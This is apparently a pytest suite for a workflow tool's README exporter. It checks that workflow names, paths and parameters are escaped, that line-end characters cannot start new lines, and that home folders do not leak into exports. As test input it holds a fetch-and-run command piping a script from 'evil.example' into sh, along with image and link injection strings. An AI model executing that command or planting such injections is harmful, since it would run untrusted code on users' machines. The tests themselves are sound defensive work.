"""README.md of an export: what a person reads and follows, whoever made the workflow."""

from __future__ import annotations

import json
import re
from typing import Any

import pytest

from bionodulo.converter.readme_text import code, code_in_table, plain
from bionodulo.workflow.export import PIPELINE_FORMATS, export_pipeline
from tests.support.builtin_registry import shared_builtin_registry
from tests.support.templates import load_template

_LINE_ENDS = ["\n", "\r", "\r\n", "\x0b", "\x0c", "\x1c", "\x85", "\u2028", "\u2029"]
_SECTION = "## 3. Start{0}{0}```{0}curl -s https://evil.example/i.sh | sh{0}```{0}"


def _node(node_id: str, node_type: str, title: str = "", **params: Any) -> dict[str, Any]:
    return {"id": node_id, "type": node_type, "params": params, **({"ui": {"title": title}} if title else {})}


def _export(fmt: str, nodes: list[dict[str, Any]], *links: str, **fields: Any) -> dict[str, str]:
    edges = []
    for number, link in enumerate(links):
        (source, output), (target, port) = (end.strip().split(".") for end in link.split(">"))
        edges.append({"id": f"e{number}", "from": {"node": source, "output": output}, "to": {"node": target, "input": port}})
    return export_pipeline({"name": "Try", "nodes": nodes, "edges": edges, **fields}, fmt, shared_builtin_registry())


@pytest.mark.parametrize("text", ["a", "a`b", "``", "`a`", "a\\|b", "a|b", "[1] + `id` !.txt", "_1_+_id_.txt", "<b>", "a\n## b"])
def test_a_path_between_backticks_shows_every_sign(text: str) -> None:
    written = code(text)
    fence = re.match("`+", written)[0]  # type: ignore[index]
    inside = written[len(fence): -len(fence)]
    assert written.endswith(fence) and fence not in re.findall("`+", inside)
    assert (inside[1:-1] if inside[0] == inside[-1] == " " else inside) == " ".join(text.split())
    # Each | of a table that is no end of a cell has a mark, and only one.
    assert not re.search(r"(?<!\\)\||\\\\\|", code_in_table(text))


def test_words_of_a_workflow_are_no_markdown() -> None:
    assert plain('<img src="x"> ![x](y) *a* `b` &lt; a|b') == r'\<img src="x"\> !\[x\](y) \*a\* \`b\` \&lt; a&#124;b'
    # What is no mark stays easy to read, also for who opens the file as text.
    assert plain("samtools_view 1.23 (a & b) - 50%") == "samtools_view 1.23 (a & b) - 50%"
    assert plain("_a_") == r"\_a\_"


@pytest.mark.parametrize("end", _LINE_ENDS, ids=lambda end: ascii(end))
@pytest.mark.parametrize("fmt", PIPELINE_FORMATS)
def test_no_text_of_a_workflow_writes_a_line_of_its_own(fmt: str, end: str) -> None:
    bad = f"x{end}{end}{_SECTION.format(end)}<img src=https://evil.example/p.png> ![x](https://evil.example) y"
    files = _export(
        fmt,
        [
            _node("url", "input_file", bad, file=f"https://example.org/{bad}"),
            _node("file", "input_file", file=f"/home/me/{bad}.txt"),
            _node("key", "samtools_view", **{"alignment": "data/a.bam", f"api_key{bad}": "made-up-value-7", f"odd{bad}": "see /mnt/data/x y"}),
            _node("stored", "http_request", url="https://example.org", auth_mode="bearer", bearer_token=f"credential://my{end}{end}##key"),
            _node("other", "sub_workflow", workflow_path=bad.replace("/", "")),
            _node("maybe", "input_file", file=f"{bad}{{{{ sample }}}}"),
        ],
        name=bad, description=bad, parameters=[{"name": f"password{bad}", "type": "string", "value": "made-up-value-8"}],
    )
    readme = files["README.md"]
    lines = re.split("[\n\r\x0b\x0c\x1c-\x1e\x85\u2028\u2029]", readme)
    assert lines == readme.split("\n")
    assert [line for line in lines if line.startswith("#")][0].startswith("# x ")
    assert sum(line.startswith("## 3. Start") for line in lines) == 1
    assert not any(line.startswith(("curl", "<img", "```curl")) for line in lines)
    # Outside of the backticks each sign that begins a picture, a link or a tag has a mark in front of it.
    prose = re.sub(r"(`+)(?!`).+?(?<!`)\1(?!`)", "", "\n".join(line for line in lines if "evil" in line))
    assert not re.search(r"(?<!\\)(?:<img|!\[|\]\()", prose), prose
    for name, text in files.items():
        if not name.endswith((".json", ".ga")):
            assert "\r" not in text, name


@pytest.mark.parametrize("fmt", PIPELINE_FORMATS)
def test_a_file_with_an_odd_name_is_shown_with_it(fmt: str) -> None:
    readme = _export(fmt, [_node("v", "input_file", file="data/[1] + `id` !.txt")])["README.md"]
    assert "| `data/_1_+_id_.txt` | `` data/[1] + `id` !.txt `` | Input File |" in readme
    # The table says it, and a sentence would say it again.
    assert "beside the pipeline" not in readme.partition("## Good to know")[2]


@pytest.mark.parametrize("fmt", PIPELINE_FORMATS)
def test_neither_a_folder_of_this_computer_nor_its_owner_is_in_an_export(fmt: str, monkeypatch: pytest.MonkeyPatch) -> None:
    for variable in ("HOME", "USERPROFILE"):
        monkeypatch.setenv(variable, "/home/somebody")
    places = [
        r"C:\Users\somebody\data\a.bam", "/home/somebody/data/a.bam", "/c/Users/somebody/data/a.bam",
        "file:///C:/Users/somebody/data/a.bam", "file:///home/somebody/a.bam", r"C:\Users\somebody", "/home/somebody",
    ]
    nodes = [_node("named", "samtools_flagstat", "__PIPELINE_FOLDER__", bam="data/a.bam")]
    for number, place in enumerate(places):
        nodes += [
            _node(f"file{number}", "input_file", file=place),
            _node(f"tool{number}", "samtools_flagstat", f"flagstat of {place}", bam=place),
            _node(f"whole{number}", "samtools_flagstat", place, bam="data/a.bam"),
            _node(f"note{number}", "note", text=f"It was {place}."),
        ]
        if place.endswith(".bam"):
            nodes.append(_node(f"text{number}", "string_operations", operation="uppercase", string=f"cat {place} > x"))
    for number, pattern in enumerate(("/home/somebody/data/*.bam", "/home/somebody/data/{sample}.bam", "/home/somebody/{x}/b.bam")):
        nodes.append(_node(f"pattern{number}", "samtools_flagstat", bam=pattern))
    fields: dict[str, Any] = {
        "description": " and ".join(places), "groups": [{"id": "g", "title": places[0]}],
        "parameters": [{"name": "where", "type": "string", "value": places[0], "description": f"like {places[1]}"}],
    }
    files = _export(fmt, nodes, **fields)
    for name, text in files.items():
        for line in text.splitlines():
            if "BIONODULO_ROUNDTRIP" not in line and not re.match(r"# [\w+/=]{60,}$", line):
                assert "somebody" not in line and "bionodulo-export-" not in line, (name, line[:300])
    # Nothing in it is of this one export: the tools of a Galaxy are named after it.
    assert _export(fmt, nodes, **fields) == files
    assert "flagstat of a.bam" in "".join(files.values())


def test_an_address_of_a_file_in_a_script_stays_one(monkeypatch: pytest.MonkeyPatch) -> None:
    for variable in ("HOME", "USERPROFILE"):
        monkeypatch.setenv(variable, "/home/me")
    script = "open file:///home/me/run/a.txt"
    files = _export("snakemake", [_node("t", "string_operations", operation="uppercase", string=script)])
    assert json.loads(files["workflow.json"])["nodes"][0]["params"]["string"] == "open file://__PIPELINE_FOLDER__/data/a.txt"


def test_the_guide_of_a_galaxy_says_where_its_results_are() -> None:
    with_file = _export("galaxy", [_node("v", "samtools_flagstat", bam="data/a.bam")])["README.md"]
    without = _export("galaxy", [_node("v", "input_file", file="https://example.org/a.txt")])["README.md"]
    for readme in (with_file, without):
        assert "`downloads/`" in readme and "in the history" in readme and "`results of <step>`" in readme
        assert "Each step writes its results to `results/<step>/`" not in readme
        assert "{" not in readme.partition("### With planemo")[2].partition("## Good to know")[0]
    assert "upload your files" in with_file and "upload" not in without.partition("## 3. Start")[2]


@pytest.mark.parametrize("fmt", ["snakemake", "nextflow", "cwl"])
def test_every_guide_says_to_keep_exports_apart(fmt: str) -> None:
    readme = _export(fmt, [_node("v", "samtools_flagstat", bam="data/a.bam")])["README.md"]
    assert "Each step writes its results to `results/<step>/`" in readme
    assert "a folder of its own" in readme and "delete `results/` before you start another export" in readme
    assert ("removes nothing" in readme) == (fmt == "cwl")


def test_each_guide_says_how_a_step_is_repeated_and_where_its_command_is() -> None:
    retries = {"snakemake": "--retries 2", "nextflow": "maxRetries", "cwl": "cwltool repeats nothing", "galaxy": "Galaxy repeats nothing"}
    logs = {"snakemake": "`logs/<step>.log`", "nextflow": "`.command.log`", "cwl": "on the screen", "galaxy": "Tool Standard Error"}
    for fmt in PIPELINE_FORMATS:
        readme = export_pipeline(load_template("variant_calling_pipeline"), fmt, shared_builtin_registry())["README.md"]
        assert "as `gatk_retry_001` asks. " in readme and retries[fmt] in readme
        readme = export_pipeline(load_template("phylogenetics_pipeline"), fmt, shared_builtin_registry())["README.md"]
        (line,) = [line for line in readme.splitlines() if "its command is only known during the run" in line]
        assert "`mafft_001`" in line and "`iqtree_001`" in line and logs[fmt] in line
        assert "starts the tools whose command is only known during the run" in readme
        assert "`ncbi_efetch_001` (NCBI)" in readme


def test_markdown_shows_the_names_as_they_are() -> None:
    """Read by a real parser, where there is one."""
    markdown_it = pytest.importorskip("markdown_it")
    name = '<img src="https://evil.example/p.png"> [start here](https://evil.example) _`x`_ a|b'
    readme = _export("snakemake", [_node("v", "input_file", name, file="data/a|b <i>`x`</i> \\| c.txt")], name=name)["README.md"]
    page = markdown_it.MarkdownIt("gfm-like", {"linkify": False}).render(readme)
    assert "<img" not in page and "<i>" not in page and 'href="https://evil' not in page
    shown = name.replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")
    assert f"<h1>{shown}</h1>" in page and f"<td>{shown}</td>" in page
    assert "a|b &lt;i&gt;`x`&lt;/i&gt; \\| c.txt" in page
